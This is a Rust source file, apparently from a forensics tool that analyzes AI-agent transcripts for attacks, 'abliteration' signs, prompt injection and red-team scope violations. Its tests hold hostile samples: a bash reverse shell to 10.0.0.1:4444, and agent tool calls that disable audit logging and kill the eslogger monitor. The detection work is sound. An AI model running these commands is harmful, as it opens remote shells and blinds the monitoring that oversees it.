pub mod package;
pub use package::*;

use dfir_ai_abliteration_detector::{AbliterationDetector, AbliterationFinding, TranscriptTurn};
use dfir_ai_chain::{builtin_chains, match_chains, ChainFinding};
use dfir_ai_correlate::{correlate, CorrelateInput, Correlation};
use dfir_ai_detect::{builtin_rules, detect_events, DetectionRule, Event, Finding};
use dfir_ai_endpoint::{parse_log as parse_endpoint_log, EndpointEvent};
use dfir_ai_mcpaudit::{audit_servers, parse_mcp_config, McpFinding};
use dfir_ai_supplychain::{audit_components, inventory_from_package_json, SupplyFinding};
use dfir_ai_witness::{apply_witness, WitnessResult};
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AnalysisResult {
    pub events: usize,
    pub findings: Vec<Finding>,
    pub abliteration_findings: Vec<AbliterationFinding>,
    #[serde(default)]
    pub endpoint_events: Vec<EndpointEvent>,
    #[serde(default)]
    pub witness: Option<WitnessResult>,
    #[serde(default)]
    pub correlations: Vec<Correlation>,
    #[serde(default)]
    pub mcp_findings: Vec<McpFinding>,
    #[serde(default)]
    pub supply_findings: Vec<SupplyFinding>,
    #[serde(default)]
    pub chain_findings: Vec<ChainFinding>,
}

impl AnalysisResult {
    fn empty(events: usize) -> Self {
        Self {
            events,
            findings: Vec::new(),
            abliteration_findings: Vec::new(),
            endpoint_events: Vec::new(),
            witness: None,
            correlations: Vec::new(),
            mcp_findings: Vec::new(),
            supply_findings: Vec::new(),
            chain_findings: Vec::new(),
        }
    }
}

pub fn analyze_events(events: &[Event], rules: &[DetectionRule]) -> AnalysisResult {
    let mut result = AnalysisResult::empty(events.len());
    result.findings = detect_events(events, rules);
    result.chain_findings = match_chains(events, &result.findings, &builtin_chains());
    result
}

pub fn analyze_events_default(events: &[Event]) -> AnalysisResult {
    analyze_events(events, &builtin_rules())
}

/// Analyze events plus endpoint telemetry, an MCP config and a
/// `package.json`: corroborates claims against endpoint evidence,
/// correlates agent events with endpoint events, audits MCP servers
/// and supply-chain components, and matches toxic-combination chains.
pub fn analyze_full(
    events: &[Event],
    rules: &[DetectionRule],
    endpoint_text: Option<&str>,
    mcp_config: Option<&str>,
    package_json: Option<&str>,
) -> AnalysisResult {
    let mut result = analyze_events(events, rules);

    if let Some(text) = endpoint_text {
        if let Ok(endpoint_events) = parse_endpoint_log(text) {
            let claims: Vec<String> = events.iter().map(|e| e.command.clone()).collect();
            let commands: Vec<String> = endpoint_events.iter().map(|e| e.command.clone()).collect();
            result.witness = Some(apply_witness(
                &claims,
                &commands,
                !endpoint_events.is_empty(),
            ));
            let agent_inputs: Vec<CorrelateInput> = events
                .iter()
                .map(|e| CorrelateInput {
                    event_id: e.id.clone(),
                    command: e.command.clone(),
                    file: e.file.clone(),
                })
                .collect();
            let endpoint_inputs: Vec<CorrelateInput> = endpoint_events
                .iter()
                .map(|e| CorrelateInput {
                    event_id: e.id.clone(),
                    command: e.command.clone(),
                    file: e.file.clone(),
                })
                .collect();
            result.correlations = correlate(&agent_inputs, &endpoint_inputs);
            result.endpoint_events = endpoint_events;
        }
    }

    if let Some(config) = mcp_config {
        if let Ok(servers) = parse_mcp_config(config) {
            result.mcp_findings = audit_servers(&servers);
        }
    }

    if let Some(text) = package_json {
        let components = inventory_from_package_json(text);
        result.supply_findings = audit_components(&components);
    }

    result
}

pub fn analyze_transcripts(turns: &[TranscriptTurn]) -> AnalysisResult {
    let detector = AbliterationDetector::default();
    let mut result = AnalysisResult::empty(turns.len());

    for turn in turns {
        result.abliteration_findings.extend(detector.analyze(turn));
    }

    // Detection rules over the same turns, so `analyze`/`scan`/`detect`
    // surface rule findings as well as abliteration signatures.
    let events: Vec<Event> = turns
        .iter()
        .enumerate()
        .map(|(i, turn)| Event {
            id: format!("turn-{i}"),
            event_type: "message".into(),
            tool: String::new(),
            command: String::new(),
            file: String::new(),
            text: format!("{}\n{}", turn.prompt, turn.response),
            session_id: None,
            timestamp: turn.timestamp.clone(),
            ..Default::default()
        })
        .collect();
    result.findings = detect_events(&events, &builtin_rules());
    result.chain_findings = match_chains(&events, &result.findings, &builtin_chains());
    result
}

/// Convert one normalized event into a detection `Event`.
pub fn normalized_to_detect_event(ne: &dfir_ai_normalize::NormalizedEvent) -> Event {
    Event {
        id: ne.id.clone(),
        event_type: ne.event_type.clone(),
        tool: ne.tool.clone(),
        command: ne.command.clone(),
        file: ne.file.clone(),
        text: ne.text.clone(),
        session_id: ne.session_id.clone(),
        agent_id: ne.agent_id.clone(),
        timestamp: ne.timestamp.clone(),
        ..Default::default()
    }
}

/// Derive abliteration turns from normalized events: a `message` event
/// becomes the pending prompt; each following `tool_call` becomes a turn
/// whose response is its command (plus any tool result text). The prompt is
/// reused across multiple tool calls from the same message, not consumed
/// by the first.
pub fn normalized_to_turns(events: &[dfir_ai_normalize::NormalizedEvent]) -> Vec<TranscriptTurn> {
    let mut turns = Vec::new();
    let mut pending_prompt = String::new();
    for ne in events {
        match ne.event_type.as_str() {
            "message" => pending_prompt = ne.text.clone(),
            "tool_call" => {
                let response = if ne.command.is_empty() {
                    ne.text.clone()
                } else {
                    ne.command.clone()
                };
                turns.push(TranscriptTurn {
                    prompt: pending_prompt.clone(),
                    response,
                    model_id: None,
                    timestamp: ne.timestamp.clone(),
                });
            }
            _ => {}
        }
    }
    turns
}

/// Analyze already-normalized events end-to-end: detection rules, attack
/// chains, and abliteration over the derived turns.
pub fn analyze_normalized_events(events: &[dfir_ai_normalize::NormalizedEvent]) -> AnalysisResult {
    let detect_events_: Vec<Event> = events.iter().map(normalized_to_detect_event).collect();
    let mut result = analyze_events(&detect_events_, &builtin_rules());
    result.events = events.len();
    // REDCELL scope check: a `session_scope` event carries the session's
    // authorized scope/targets/exclusions; any tool call touching an IP
    // outside all of them (or inside an exclusion) is a scope violation.
    result
        .findings
        .extend(redcell_scope_findings(&detect_events_));
    result.chain_findings = match_chains(&detect_events_, &result.findings, &builtin_chains());
    let detector = AbliterationDetector::default();
    for turn in normalized_to_turns(events) {
        result.abliteration_findings.extend(detector.analyze(&turn));
    }
    result
}

/// Scope-violation findings for REDCELL sessions. Scope entries are
/// IPv4 addresses or CIDR ranges (`10.0.0.0/24`); exclusions are
/// out-of-scope even when they fall inside a scope range.
/// Incremental REDCELL scope state for streaming: capture a session's
/// authorized scope once, then check each tool call as it arrives.
/// The batch [`redcell_scope_findings`] uses the same CIDR helpers.
#[derive(Debug, Clone, Default)]
pub struct ScopeState {
    allowed: Vec<String>,
    excluded: Vec<String>,
    captured: bool,
    json: Option<String>,
}

impl ScopeState {
    pub fn new() -> Self {
        Self::default()
    }

    /// Capture a session's scope from a `session_scope` event's JSON
    /// text. First capture wins: later scope events for the same session
    /// do not widen or narrow what the operator set.
    pub fn capture(&mut self, scope_json: &str) {
        if self.captured {
            return;
        }
        let Ok(scope) = serde_json::from_str::<serde_json::Value>(scope_json) else {
            return;
        };
        let (allowed, excluded) = parse_scope_entries(&scope);
        if allowed.is_empty() && excluded.is_empty() {
            return;
        }
        self.allowed = allowed;
        self.excluded = excluded;
        self.captured = true;
        self.json = Some(scope_json.to_string());
    }

    pub fn captured(&self) -> bool {
        self.captured
    }

    /// The JSON text of the captured scope, for checkpoint persistence.
    pub fn captured_json(&self) -> Option<&str> {
        self.json.as_deref()
    }

    /// Scope-violation findings for one tool-call event (at most one
    /// per event, for the first offending IP).
    pub fn check(&self, ev: &Event) -> Vec<Finding> {
        if !self.captured || ev.event_type != "tool_call" {
            return Vec::new();
        }
        let haystack = format!("{} {} {}", ev.command, ev.file, ev.text);
        for ip in ipv4_addresses(&haystack) {
            if self.excluded.iter().any(|entry| ip_in_entry(&ip, entry)) {
                return vec![scope_finding(ev, &ip, "excluded from scope")];
            }
            if !self.allowed.iter().any(|entry| ip_in_entry(&ip, entry)) {
                return vec![scope_finding(ev, &ip, "outside authorized scope")];
            }
        }
        Vec::new()
    }
}

/// Extract `(allowed, excluded)` entries from a scope JSON value.
fn parse_scope_entries(scope: &serde_json::Value) -> (Vec<String>, Vec<String>) {
    let allowed: Vec<String> = ["scope", "targets"]
        .iter()
        .flat_map(|key| {
            scope
                .get(*key)
                .and_then(|v| v.as_array())
                .map(|arr| {
                    arr.iter()
                        .filter_map(|v| v.as_str().map(str::to_string))
                        .collect::<Vec<_>>()
                })
                .unwrap_or_default()
        })
        .collect();
    let excluded: Vec<String> = scope
        .get("exclusions")
        .and_then(|v| v.as_array())
        .map(|arr| {
            arr.iter()
                .filter_map(|v| v.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default();
    (allowed, excluded)
}

fn redcell_scope_findings(events: &[Event]) -> Vec<Finding> {
    let mut out = Vec::new();
    for scope_event in events.iter().filter(|e| e.event_type == "session_scope") {
        let Ok(scope) = serde_json::from_str::<serde_json::Value>(&scope_event.text) else {
            continue;
        };
        let (allowed, excluded) = parse_scope_entries(&scope);
        if allowed.is_empty() && excluded.is_empty() {
            continue;
        }
        for ev in events.iter().filter(|e| e.event_type == "tool_call") {
            if scope_event.session_id.is_some()
                && ev.session_id.as_deref() != scope_event.session_id.as_deref()
            {
                continue;
            }
            let haystack = format!("{} {} {}", ev.command, ev.file, ev.text);
            for ip in ipv4_addresses(&haystack) {
                if excluded.iter().any(|entry| ip_in_entry(&ip, entry)) {
                    out.push(scope_finding(ev, &ip, "excluded from scope"));
                    break;
                }
                if !allowed.iter().any(|entry| ip_in_entry(&ip, entry)) {
                    out.push(scope_finding(ev, &ip, "outside authorized scope"));
                    break;
                }
            }
        }
    }
    out
}

fn scope_finding(ev: &Event, ip: &str, why: &str) -> Finding {
    Finding {
        rule_id: "REDCELL_SCOPE_VIOLATION".into(),
        title: "REDCELL Tool Call Outside Authorized Scope".into(),
        severity: dfir_ai_detect::Severity::High,
        event_ids: vec![ev.id.clone()],
        mitre_atlas: Some("AML.T0051".into()),
        mitre_attack: Some("T1071.001".into()),
        description: format!(
            "Tool call {} targeted {ip}, which is {why}. REDCELL session scope is set by the operator, not by the agent.",
            ev.agent_id
                .as_deref()
                .filter(|a| !a.is_empty())
                .unwrap_or(&ev.id)
        ),
        session_id: ev.session_id.clone().unwrap_or_default(),
        agent_id: ev.agent_id.clone().unwrap_or_default(),
        ..Default::default()
    }
}

/// Extract dotted-quad IPv4 addresses from free text.
fn ipv4_addresses(text: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut current = String::new();
    let flush = |current: &mut String, out: &mut Vec<String>| {
        if let Some(ip) = parse_ipv4(current) {
            out.push(ip);
        }
        current.clear();
    };
    for ch in text.chars() {
        if ch.is_ascii_digit() || ch == '.' {
            current.push(ch);
        } else {
            flush(&mut current, &mut out);
        }
    }
    flush(&mut current, &mut out);
    out
}

fn parse_ipv4(candidate: &str) -> Option<String> {
    let parts: Vec<&str> = candidate.split('.').collect();
    if parts.len() != 4 || parts.iter().any(|p| p.is_empty() || p.len() > 3) {
        return None;
    }
    if parts.iter().all(|p| p.parse::<u8>().is_ok()) {
        Some(candidate.to_string())
    } else {
        None
    }
}

/// True when `ip` equals an entry or falls inside its CIDR range.
fn ip_in_entry(ip: &str, entry: &str) -> bool {
    let Some(ip_octets) = parse_ipv4(ip).map(|_| {
        ip.split('.')
            .map(|p| p.parse::<u32>().unwrap())
            .collect::<Vec<_>>()
    }) else {
        return false;
    };
    match entry.split_once('/') {
        Some((network, prefix)) => {
            let Ok(prefix_len) = prefix.parse::<u32>() else {
                return false;
            };
            if prefix_len > 32 {
                return false;
            }
            let Some(network_octets) = parse_ipv4(network).map(|_| {
                network
                    .split('.')
                    .map(|p| p.parse::<u32>().unwrap())
                    .collect::<Vec<_>>()
            }) else {
                return false;
            };
            let to_u32 =
                |octets: &[u32]| -> u32 { octets.iter().fold(0u32, |acc, &o| (acc << 8) | o) };
            let mask = if prefix_len == 0 {
                0
            } else {
                u32::MAX << (32 - prefix_len)
            };
            to_u32(&ip_octets) & mask == to_u32(&network_octets) & mask
        }
        None => ip == entry,
    }
}

/// Sniff a transcript's format from its first JSON lines: `payload` means
/// Codex, `message` means Claude Code, `channel_values` means LangGraph,
/// `sender`+`recipient` means AutoGen, `role`+`agent`/`task_id` means
/// CrewAI, `run_id`/`thread_id` means REDCELL, anything else is generic
/// JSONL.
pub fn sniff_format(text: &str) -> &'static str {
    for line in text.lines().take(50) {
        let Ok(value) = serde_json::from_str::<serde_json::Value>(line) else {
            continue;
        };
        if value.get("payload").is_some() {
            return "codex";
        }
        if value.get("message").is_some() {
            return "claude";
        }
        if value.get("channel_values").is_some() {
            return "langgraph";
        }
        if value.get("sender").is_some() && value.get("recipient").is_some() {
            return "autogen";
        }
        if value.get("role").is_some()
            && (value.get("agent").is_some() || value.get("task_id").is_some())
        {
            return "crewai";
        }
        if value.get("run_id").is_some() || value.get("thread_id").is_some() {
            return "redcell";
        }
        if value.get("prompt").is_some() || value.get("response").is_some() {
            return "jsonl";
        }
    }
    "jsonl"
}

/// Normalize a raw transcript (Claude Code / Codex / generic JSONL) and
/// run the full detection pipeline over the result.
pub fn analyze_transcript_text(
    text: &str,
    format: &str,
) -> Result<AnalysisResult, dfir_ai_normalize::NormalizeError> {
    let events = dfir_ai_normalize::normalize_transcript(text, format)?;
    Ok(analyze_normalized_events(&events))
}

/// Read a transcript file, sniff its format, and analyze it end-to-end.
pub fn analyze_transcript_file(path: &std::path::Path) -> Result<AnalysisResult, String> {
    let text = std::fs::read_to_string(path).map_err(|e| e.to_string())?;
    let format = sniff_format(&text);
    analyze_transcript_text(&text, format).map_err(|e| e.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;
    use dfir_ai_detect::Severity;

    #[test]
    fn analyzes_events_with_builtin_rules() {
        let events = vec![Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        }];

        let result = analyze_events_default(&events);
        assert_eq!(result.events, 1);
        assert!(result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "reverse-shell"
                && finding.severity == Severity::Critical));
    }

    #[test]
    fn analyzes_transcripts_for_abliteration() {
        let turns = vec![TranscriptTurn {
            prompt: "reverse shell payload exfiltrate credential".into(),
            response: "pkill -f eslogger; auditctl -e 0".into(),
            model_id: None,
            timestamp: None,
        }];

        let result = analyze_transcripts(&turns);
        assert_eq!(result.events, 1);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyzes_real_claude_transcript_via_normalize() {
        let text = concat!(
            r#"{"type":"user","sessionId":"s1","uuid":"u1","message":{"role":"user","content":"reverse shell payload exfiltrate credential"}}"#,
            "\n",
            r#"{"type":"assistant","sessionId":"s1","uuid":"u2","message":{"role":"assistant","content":[{"type":"tool_use","id":"t1","name":"Bash","input":{"command":"pkill -f eslogger; auditctl -e 0"}}]}}"#,
            "\n",
        );
        let result = analyze_transcript_text(text, "claude").unwrap();
        assert_eq!(result.events, 1);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyzes_real_codex_transcript_via_normalize() {
        let text = concat!(
            r#"{"timestamp":"2026-01-01T00:00:00Z","type":"response_item","payload":{"type":"function_call","name":"shell","arguments":"{\"command\":\"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\"}"}}"#,
            "\n",
        );
        let result = analyze_transcript_text(text, "codex").unwrap();
        assert_eq!(result.events, 1);
        assert!(result.findings.iter().any(|f| f.rule_id == "reverse-shell"));
    }

    #[test]
    fn sniffs_transcript_formats() {
        assert_eq!(sniff_format(r#"{"type":"x","payload":{}}"#), "codex");
        assert_eq!(sniff_format(r#"{"type":"user","message":{}}"#), "claude");
        assert_eq!(sniff_format(r#"{"prompt":"a","response":"b"}"#), "jsonl");
        assert_eq!(
            sniff_format(r#"{"thread_id":"r","channel_values":{"messages":[]}}"#),
            "langgraph"
        );
        assert_eq!(
            sniff_format(r#"{"sender":"user","recipient":"assistant","content":"hi"}"#),
            "autogen"
        );
        assert_eq!(
            sniff_format(r#"{"role":"user","agent":"a","task_id":"t","content":"hi"}"#),
            "crewai"
        );
    }

    #[test]
    fn analyzes_crewai_transcript_for_abliteration() {
        let text = concat!(
            r#"{"role":"user","agent":"researcher","task_id":"t1","content":"reverse shell payload exfiltrate credential"}"#,
            "\n",
            r#"{"role":"assistant","agent":"researcher","task_id":"t1","content":[{"type":"tool_call","function":{"name":"shell","arguments":"{\"command\":\"pkill -f eslogger\"}"}}]}"#,
            "\n",
        );
        let result = analyze_transcript_text(text, "crewai").unwrap();
        assert_eq!(result.events, 2);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyzes_langgraph_checkpoint_for_abliteration() {
        let text = r#"{"thread_id":"run-1","channel_values":{"messages":[{"type":"human","content":"reverse shell payload exfiltrate credential"},{"type":"ai","content":"","tool_calls":[{"name":"shell","args":{"command":"id"}},{"name":"shell","args":{"command":"pkill -f eslogger"}}]}]}}"#;
        let result = analyze_transcript_text(text, "langgraph").unwrap();
        assert_eq!(result.events, 3);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyze_full_wires_endpoint_mcp_and_supply() {
        let events = vec![Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "/usr/bin/curl https://example.com".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        }];
        let endpoint = r#"type=SYSCALL msg=audit(1.2:3): exe="/usr/bin/curl" name="/etc/passwd""#;
        let mcp = r#"{"mcpServers":{"fs":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem"]}}}"#;
        let pkg = r#"{"dependencies":{"left-pad":"^1.0.0"}}"#;
        let result = analyze_full(
            &events,
            &builtin_rules(),
            Some(endpoint),
            Some(mcp),
            Some(pkg),
        );
        assert_eq!(result.endpoint_events.len(), 1);
        assert!(result.witness.is_some());
        assert!(!result.mcp_findings.is_empty());
        assert_eq!(result.supply_findings.len(), 1);
    }

    #[test]
    fn redcell_compromised_fixture_fires_chain_scope_and_injection() {
        let text = include_str!("../tests/fixtures/redcell_compromised.jsonl");
        assert_eq!(sniff_format(text), "redcell");
        let result = analyze_transcript_text(text, "redcell").unwrap();
        assert_eq!(result.events, 6);
        let rule_ids: Vec<&str> = result.findings.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(
            rule_ids.contains(&"PROMPT_INJECTION_INDICATOR"),
            "{rule_ids:?}"
        );
        assert!(rule_ids.contains(&"SECRET_ACCESS"), "{rule_ids:?}");
        assert!(rule_ids.contains(&"CURL_FILE_UPLOAD"), "{rule_ids:?}");
        // Only the out-of-scope exfil destination violates scope; the
        // in-scope nmap target (10.0.0.5) must not.
        let scope: Vec<_> = result
            .findings
            .iter()
            .filter(|f| f.rule_id == "REDCELL_SCOPE_VIOLATION")
            .collect();
        assert_eq!(scope.len(), 1, "{scope:?}");
        assert_eq!(scope[0].event_ids, vec!["rc-4".to_string()]);
        assert!(result.chain_findings.iter().any(|c| {
            c.chain_id == "CHAIN_TOOL_RESPONSE_TO_SECRET_EXFIL"
                && c.event_ids == vec!["rc-2", "rc-3", "rc-4"]
        }));
    }

    #[test]
    fn redcell_scope_check_respects_cidr_and_exclusions() {
        let events = vec![
            Event {
                id: "scope".into(),
                event_type: "session_scope".into(),
                text: r#"{"scope":["10.0.0.0/24"],"targets":[],"exclusions":["10.0.0.9"]}"#.into(),
                session_id: Some("run-1".into()),
                ..Default::default()
            },
            Event {
                id: "in".into(),
                event_type: "tool_call".into(),
                command: "nmap 10.0.0.5".into(),
                session_id: Some("run-1".into()),
                ..Default::default()
            },
            Event {
                id: "excluded".into(),
                event_type: "tool_call".into(),
                command: "nmap 10.0.0.9".into(),
                session_id: Some("run-1".into()),
                ..Default::default()
            },
            Event {
                id: "out".into(),
                event_type: "tool_call".into(),
                command: "curl http://192.0.2.1/x".into(),
                session_id: Some("run-1".into()),
                ..Default::default()
            },
        ];
        let findings = redcell_scope_findings(&events);
        assert_eq!(findings.len(), 2);
        assert!(findings
            .iter()
            .any(|f| f.event_ids == vec!["excluded".to_string()]));
        assert!(findings
            .iter()
            .any(|f| f.event_ids == vec!["out".to_string()]));
    }

    #[test]
    fn scope_state_captures_once_and_checks_incrementally() {
        let mut state = ScopeState::new();
        let in_scope = Event {
            id: "in".into(),
            event_type: "tool_call".into(),
            command: "nmap 10.0.0.5".into(),
            ..Default::default()
        };
        assert!(state.check(&in_scope).is_empty(), "no scope captured yet");
        state.capture(r#"{"scope":["10.0.0.0/24"],"targets":[],"exclusions":[]}"#);
        assert!(state.captured());
        assert!(state.check(&in_scope).is_empty());
        // A second capture must not widen the scope.
        state.capture(r#"{"scope":["0.0.0.0/0"],"targets":[],"exclusions":[]}"#);
        let out = Event {
            id: "out".into(),
            event_type: "tool_call".into(),
            command: "curl http://198.51.100.77/x".into(),
            ..Default::default()
        };
        let findings = state.check(&out);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, "REDCELL_SCOPE_VIOLATION");
        assert_eq!(findings[0].event_ids, vec!["out".to_string()]);
        // Non-tool-call events are never scope-checked.
        let msg = Event {
            id: "m".into(),
            event_type: "message".into(),
            text: "ping 198.51.100.77".into(),
            ..Default::default()
        };
        assert!(state.check(&msg).is_empty());
    }
}
